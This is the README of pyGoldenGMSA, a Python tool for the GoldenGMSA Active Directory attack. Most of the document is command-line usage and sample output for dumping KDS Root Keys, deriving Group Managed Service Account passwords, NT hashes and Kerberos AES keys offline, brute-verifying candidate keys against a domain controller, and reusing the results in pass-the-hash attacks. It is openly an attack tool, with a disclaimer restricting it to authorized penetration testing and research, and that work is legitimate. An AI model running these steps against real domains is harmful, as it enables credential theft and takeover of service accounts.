# pyGoldenGMSA

A pure Python implementation of the [GoldenGMSA](https://www.semperis.com/blog/golden-gmsa-attack/) attack, allowing **offline computation of Group Managed Service Account (gMSA) passwords** from compromised KDS Root Keys on **any platform** (Linux, macOS, Windows).

The original C# tool relies on Windows' `kdscli.dll` via P/Invoke. This project reimplements the entire cryptographic pipeline in Python — including NIST SP800-108 Counter Mode HMAC KDF and the full L0/L1/L2 key derivation hierarchy — making it usable from Linux-based attack platforms like Exegol or Kali.

## Features

- **gMSA Enumeration** — List all gMSA accounts in a domain with their SID, password ID, and linked KDS Root Key
- **KDS Root Key Dump** — Extract KDS Root Keys with full Base64 blob for offline use
- **Offline Password Computation** — Compute gMSA NT hashes from a KDS Root Key without touching the DC again
- **Wordlist Generation & Batch Hashing** — Generate all 1024 msds-ManagedPasswordID candidates and compute NT/AES keys for each offline
- **Online Verification (--verify)** — Identify the correct candidate automatically via Kerberos AS-REQ pre-auth against the KDC
- **Blob Conversion** — Convert a password blob to NTLM and Kerberos AES keys
- **Multiple Authentication Methods** — Password, Pass-the-Hash (PTH), Pass-the-Ticket (PTT), Kerberos
- **Cross-Platform** — Runs on Linux, macOS, and Windows (no `kdscli.dll` dependency)

## Installation

```bash
# Install as a standalone tool (recommended)
uv tool install git+https://github.com/felixbillieres/pyGoldenGMSA.git

# Or from a local clone
git clone https://github.com/felixbillieres/pyGoldenGMSA.git
cd pyGoldenGMSA
uv tool install .

# Or run straight from the repo without installing
uv run pygoldengmsa --help
```

The project pins Python 3.14 in `.python-version`; `uv` downloads a matching interpreter automatically, so no system Python upgrade is needed.

All LDAP operations use the pure-Python [`ldap3`](https://ldap3.readthedocs.io/) package — no compiled C extensions or system dev headers required. Kerberos authentication (ccache / `--use-kerberos`) additionally needs the system GSSAPI library; on Debian/Ubuntu/Kali:

```bash
sudo apt install libkrb5-dev
```

## Usage

All commands follow the same pattern: **`pygoldengmsa <command> [positional args] [flags]`** — the command always comes first, positional arguments (like SID) come next, and all flags (authentication, domain, etc.) come last.

```
pygoldengmsa <command> [positional] [flags]
```

https://github.com/user-attachments/assets/7e48ad7b-21eb-4230-bd3c-11f5ccea4abd

### Authentication

Authentication flags go **after** the command, not before:

```bash
# Password authentication
pygoldengmsa gmsainfo -u 'user@domain.local' -p 'Password1' -d domain.local --dc-ip 10.0.0.1

# Pass-the-Hash
pygoldengmsa gmsainfo -u 'admin' -d domain.local --dc-ip 10.0.0.1 --nt-hash aad3b435b51404ee:31d6cfe0d16ae931

# Kerberos (ccache)
pygoldengmsa gmsainfo -u 'admin' -d domain.local --dc-ip 10.0.0.1 --ccache admin.ccache
```

### Enumerate gMSA Accounts

```bash
pygoldengmsa gmsainfo -u 'user@domain.local' -p 'Pass' -d domain.local --dc-ip 10.0.0.1
```

Query a specific gMSA by passing its SID as a positional argument:

```bash
pygoldengmsa gmsainfo S-1-5-21-...-1104 -u 'user@domain.local' -p 'Pass' -d domain.local --dc-ip 10.0.0.1
```

```
sAMAccountName:         svc_sql$
objectSid:              S-1-5-21-...-1104
rootKeyGuid:            ce084ce9-df54-2fb4-4031-72b0e32860d7
L0 Index:               363
L1 Index:               23
L2 Index:               28
```

![Enumerate gMSA Accounts](docs/enumGMSA.png)

### Dump KDS Root Keys

```bash
pygoldengmsa kdsinfo -u 'user@domain.local' -p 'Pass' -d domain.local --dc-ip 10.0.0.1
```

Dump a specific root key by GUID:

```bash
pygoldengmsa kdsinfo --guid ce084ce9-df54-2fb4-4031-72b0e32860d7 -u 'user@domain.local' -p 'Pass' -d domain.local
```

![Dump KDS Root Keys](docs/dumpKDS.png)

### Compute gMSA Password (Online)

```bash
pygoldengmsa compute S-1-5-21-...-1104 -u 'user@domain.local' -p 'Pass' -d domain.local --dc-ip 10.0.0.1
```

```
NT Hash:                 1c368c74ef1bcbd4892c95a8d6de0f30
NT Hash (LM:NT):         aad3b435b51404eeaad3b435b51404ee:1c368c74ef1bcbd4892c95a8d6de0f30
Password Blob (Base64):  DNcfjC58...
```

![Compute gMSA Password (Online)](docs/onlineCompute.png)

### Compute gMSA Password (Offline)

Extract the KDS Root Key blob and Password ID from a previous `kdsinfo`/`gmsainfo` run, then compute without network access:

```bash
pygoldengmsa compute S-1-5-21-...-1104 \
    --kdskey 'AQAAAOlMCM5U37Qv...<base64>...' \
    --pwdid 'AQAAAEtEU0sC...<base64>...'
```

![Compute gMSA Password (Offline)](docs/offlineCompute.png)

### Compute gMSA Password with AES Keys (Online or Offline)

When the gMSA account name is known, `compute` also outputs Kerberos AES-256 and AES-128 keys in the same run — no separate `convert` step needed.

**Online mode** — the account name is resolved automatically from LDAP:

```bash
pygoldengmsa compute S-1-5-21-...-1104 -u 'user@domain.local' -p 'Pass' -d domain.local --dc-ip 10.0.0.1
```

**Offline mode** — pass the gMSA account name via `-u` (no LDAP auth happens in offline mode, so `-u` is used for the salt):

```bash
pygoldengmsa compute S-1-5-21-...-1104 \
    --kdskey 'AQAAAOlMCM5U37Qv...<base64>...' \
    --pwdid 'AQAAAEtEU0sC...<base64>...' \
    -u svc_sql$ -d domain.local
```

```
NT Hash:                 1c368c74ef1bcbd4892c95a8d6de0f30
NT Hash (LM:NT):         aad3b435b51404eeaad3b435b51404ee:1c368c74ef1bcbd4892c95a8d6de0f30
Password Blob (Base64):  DNcfjC58...
AES-256 Key:             8de3f9a1c07b42d6e5a8903f15c2b7d4...
AES-128 Key:             92b1f5c04e77a3d1...
```

The AES keys use the Kerberos string-to-key function (RFC 3961/3962) with the machine-account salt `UPPERDOMAINhost<name>.<domain>`.

### Generate msds-ManagedPasswordID Wordlist

When you have the KDS root key but not the original `msds-ManagedPasswordID` attribute value, generate all L1/L2 index combinations (1024 candidates) for offline password cracking:

```bash
pygoldengmsa wordlist -g f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0 -d domain.local -f domain.local
```

`-g` must be the `cn` GUID of the msKds-ProvRootKey object that protects the target gMSA, and `-d`/`-f` the domain/forest names as embedded in the real password ID.

### Compute NT Hashes from a Wordlist (Offline)

Feed the generated wordlist file back to `compute` with the leaked KDS root key to derive one NT hash per candidate, without any network access:

```bash
pygoldengmsa compute S-1-5-21-...-1104 \
    --kdskey 'AQAAAOlMCM5U37Qv...<base64>...' \
    --pwdid-file f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0.txt
```

`--kdskey` accepts either the serialized blob printed by `kdsinfo` ("Base64 blob: ..."), or the raw base64 `msKds-RootKeyData` attribute value (e.g. dumped via bloodyAD). With raw key data the missing `msKds-*` attributes get their standard AD defaults and the root key GUID is taken from the password ID candidates — so the wordlist must be generated with `-g <cn>` of the msKds-ProvRootKey object that protects the gMSA.

```
SID:                    S-1-5-21-...-1104
Candidates computed:    1024 of 1024 (failed: 0)
Unique NT hashes:       1024
NT hashes written to:   f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0_hashes.txt
```

The output file contains one NT hash per line, in the same order as the wordlist file. Verify the correct candidate by attempting authentication with each hash (pass-the-hash).

### Compute AES Keys from a Wordlist (Offline)

Newer Windows Server versions prefer Kerberos AES over NTLM. Use `--hash-type aes256` to have `compute` derive the Kerberos AES-256 key for every candidate instead, using the RFC 3962 string-to-key function with the machine-account salt (requires the gMSA account name and domain):

```bash
pygoldengmsa compute S-1-5-21-...-1104 \
    --kdskey 'QUR7C+QGFtb...<base64 msKds-RootKeyData>...' \
    --pwdid-file f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0.txt \
    --hash-type aes256 \
    -u svc_sql$ -d domain.local
```

```
SID:                    S-1-5-21-...-1104
Principal:              domain.local\svc_sql$
Salt:                   DOMAIN.LOCALhostsvc_sql.domain.local
Hash type:              aes256
Candidates computed:    1024 of 1024 (failed: 0)
Keys written to:        f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0_aes256keys.txt
```

One AES-256 key per line, in the same order as the input file. Verify the correct key with Kerberos over-pass-the-hash authentication. `--hash-type ntlm` (default) and `--hash-type aes128` are also available.

### Identify the Correct Candidate Online (--verify)

Instead of checking the 1024 candidate keys by hand, pass `--verify`: after writing the key file, the tool sends a Kerberos AS-REQ (PA-ENC-TIMESTAMP pre-authentication) for every candidate against `--dc-ip` and reports the one the KDC accepts. A key that yields a TGT instead of `KDC_ERR_PREAUTH_FAILED` is the correct one — the over-pass-the-hash validation of the C# tool:

```bash
pygoldengmsa compute S-1-5-21-...-1104 \
    --kdskey 'QUR7C+QGFtb...<base64 msKds-RootKeyData>...' \
    --pwdid-file f06c3c8d-b2c2-4cc6-9a1a-8b3b3c82b9f0.txt \
    --hash-type aes256 \
    --verify \
    -u svc_sql$ -d domain.local --dc-ip 10.0.0.1
```

```
[*] Verifying 1024 candidate aes256 keys against 10.0.0.1 ...
[V] Correct candidate found!
Candidate line:         565 of f06c3c8d-...txt
Password ID (base64):   AQAAAEtEU0sCAAAA...
NTLM Hash:              e5bd292bfe70b7359398e07fcbc2559c
NTLM Hash (LM:NT):      aad3b435b51404eeaad3b435b51404ee:e5bd292bfe70b7359398e07fcbc2559c
AES-256 Key:            a87526beef4fc20226e37c4dc541420fb3035333c287b57c5637feb0a91751c8
AES-128 Key:            55af3c3c41709365dcc1ea6efe121fad
```

Verification is an online operation: each rejected candidate generates a pre-auth failure event on the DC (4768), so a full sweep of 1024 candidates is visible in the DC security log. Requires the gMSA account name `-u svc_sql$`; works with all three hash types (RC4 pre-auth for `ntlm`, etype 18/17 for AES). If no candidate is accepted, the username, domain, root key GUID or wordlist domain/forest do not match the target gMSA.

### Convert Password Blob to NTLM and AES Keys

Once you have identified the correct gMSA password blob (the "Password Blob (Base64)" printed by `compute`), convert it to Kerberos AES keys for over-pass-the-hash against AES-enabled domains:

```bash
pygoldengmsa convert -b 'DNcfjC58...<base64 password blob>...' -u svc_sql$ -d domain.local
```

```
domain.local\svc_sql$
NTLM Hash:              1c368c74ef1bcbd4892c95a8d6de0f30
AES-256 Key:            8de3f9a1c07b42d6e5a8903f15c2b7d4...
AES-128 Key:            92b1f5c04e77a3d1...
```

The keys implement the Kerberos string-to-key function (RFC 3961/3962: PBKDF2-HMAC-SHA1, 4096 iterations) with the machine-account salt `UPPERDOMAINhostname.lower.domain`.

### Verify Computed Hash with Pass-the-Hash

The computed NT hash can be verified by using it for authentication:

![Pass-the-Hash Verification](docs/testPassTheHash.png)

## How It Works

1. **KDS Root Key** is read from AD (`CN=Master Root Keys,CN=Group Key Distribution Service,CN=Services,CN=Configuration`)
2. **L0 Key** is derived via SP800-108 CTR HMAC KDF from the root key data
3. **L1 Key** is derived from L0 with a security descriptor mixed into the context
4. **L2 Key** is derived from L1 by iterating through the key hierarchy
5. **gMSA Password** (256 bytes) is derived from L2 using the account's SID as context and `"GMSA PASSWORD\0"` as the KDF label
6. **NT Hash** = MD4 of the 256-byte password blob

For a deep technical dive, see the accompanying blog post: [pyGoldenGMSA - Reversing Windows DLLs to Compute gMSA Passwords on Linux](https://felixbillieres.github.io/)

## Credits

- **Yuval Gordon** ([@YuG0rd](https://twitter.com/YuG0rd)) — Original [GoldenGMSA research](https://www.semperis.com/blog/golden-gmsa-attack/) at Semperis
- **Semperis** — Original [C# GoldenGMSA tool](https://github.com/Semperis/GoldenGMSA)
- **Jordan Borean** ([@jborean93](https://github.com/jborean93)) — [dpapi-ng](https://github.com/jborean93/dpapi-ng) Python library (reference for KDF implementation)
- **Microsoft** — [MS-GKDI](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gkdi/) protocol specification

## Disclaimer

This tool is provided for **authorized penetration testing** and **security research** only. Unauthorized use against systems you do not own or have explicit permission to test is illegal. The author assumes no liability for misuse.

## License

MIT License - See [LICENSE](LICENSE) for details.

## Author

**Felix Billieres** — [felixbillieres.github.io](https://felixbillieres.github.io/) | [GitHub](https://github.com/felixbillieres)
